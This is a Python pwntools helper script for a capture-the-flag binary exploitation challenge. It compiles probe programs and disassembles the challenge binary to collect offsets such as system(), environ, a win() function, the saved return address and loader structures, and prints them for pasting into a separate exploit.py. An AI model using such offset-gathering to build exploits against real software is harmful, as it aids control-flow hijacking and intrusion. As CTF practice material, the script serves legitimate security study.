#!/usr/bin/env python3
"""Run inside the challenge Docker container: python3 get_addr.py"""

from pwn import *
import json
import os
import re
import subprocess
from pathlib import Path


HERE = Path(__file__).resolve().parent
if (HERE / "chal").is_file():
    BINARY = HERE / "chal"
elif (HERE / "dist" / "share" / "chal").is_file():
    BINARY = HERE / "dist" / "share" / "chal"
else:
    raise FileNotFoundError("cannot find chal; copy get_addr.py beside the binary")


def stack_offset():
    source = r'''
        #define _GNU_SOURCE
        #include <dlfcn.h>
        #include <stdio.h>
        int main(void) {
            void **end = (void **)dlsym(RTLD_DEFAULT, "__libc_stack_end");
            void *rbp = __builtin_frame_address(0);
            printf("%ld\n", (long)((char *)rbp + 8 - (char *)*end));
            return 0;
        }
        '''
    name = f"/tmp/stack_probe_{os.getpid()}.c"
    with open(name, "w") as f:
        f.write(source)
    try:
        subprocess.run(
            ["gcc", "-O0", "-fno-omit-frame-pointer", name, "-ldl", "-o", "/tmp/stack_probe"],
            check=True,
        )
        return int(subprocess.check_output(["/tmp/stack_probe"], text=True).strip())
    finally:
        for path in (name, "/tmp/stack_probe"):
            try:
                os.unlink(path)
            except FileNotFoundError:
                pass


def stack_end_environ_offset():
    source = r'''
        #define _GNU_SOURCE
        #include <dlfcn.h>
        #include <stdio.h>
        extern char **environ;
        int main(void) {
            void **end = (void **)dlsym(RTLD_DEFAULT, "__libc_stack_end");
            printf("%ld\n", (long)((char *)*end - (char *)environ));
            return 0;
        }
        '''
    name = f"/tmp/stack_env_probe_{os.getpid()}.c"
    with open(name, "w") as f:
        f.write(source)
    try:
        subprocess.run(
            ["gcc", "-O0", name, "-ldl", "-o", "/tmp/stack_env_probe"],
            check=True,
        )
        return int(subprocess.check_output(["/tmp/stack_env_probe"], text=True).strip())
    finally:
        for path in (name, "/tmp/stack_env_probe"):
            try:
                os.unlink(path)
            except FileNotFoundError:
                pass


def win_offset(binary):
    strings = subprocess.check_output(
        ["strings", "-tx", "-a", binary], text=True
    )
    sh = next(int(line.split()[0], 16) for line in strings.splitlines()
              if line.split(maxsplit=1)[-1] == "/bin/sh")
    lines = subprocess.check_output(
        ["objdump", "-d", "-Mintel", binary], text=True
    ).splitlines()
    current = None
    for line in lines:
        address = re.match(r"^\s*([0-9a-fA-F]+):", line)
        if address and "endbr64" in line:
            current = int(address.group(1), 16)
        if "lea" in line and f"# {sh:x}" in line:
            if current is not None:
                return current
    raise RuntimeError("cannot locate win() from /bin/sh reference")


def slime_ptrs_offset(binary):
    disassembly = subprocess.check_output(
        ["objdump", "-d", "-Mintel", binary], text=True
    )
    targets = []
    for line in disassembly.splitlines():
        if "lea" not in line or "#" not in line:
            continue
        try:
            target = int(line.rsplit("#", 1)[1].split()[0], 16)
        except ValueError:
            continue
        if target >= 0x4040:
            targets.append(target)
    if not targets:
        raise RuntimeError("cannot locate slime_ptrs")
    return min(targets)


def main():
    binary = str(BINARY)
    chal = ELF(binary, checksec=False)
    p = process(binary)
    libs = p.libs()
    libc_path, libc_base = next((path, base) for path, base in libs.items()
                                if "libc.so.6" in path)
    ld_path, ld_base = next((path, base) for path, base in libs.items()
                            if path.endswith("ld-linux-x86-64.so.2"))
    p.close()

    libc = ELF(libc_path, checksec=False)
    ld = ELF(ld_path, checksec=False)
    offsets = {
        "ld_rtld_global": ld.symbols["_rtld_global"],
        "ld_r_debug": ld.symbols["_r_debug"],
        "ld_stack_end": ld.symbols["__libc_stack_end"],
        "libc_system": libc.symbols["system"],
        "libc_environ": libc.symbols["environ"],
        "win": win_offset(binary),
        "pie_dynamic": chal.get_section_by_name(".dynamic").header.sh_addr,
        "slime_ptrs": slime_ptrs_offset(binary),
        "main_saved_rip": stack_offset(),
        "stack_end_environ": stack_end_environ_offset(),
    }

    print(json.dumps(offsets, indent=2))
    print("\n# paste these into exploit.py")
    for key, value in offsets.items():
        print(f"{key.upper()} = {value:#x}")


if __name__ == "__main__":
    main()
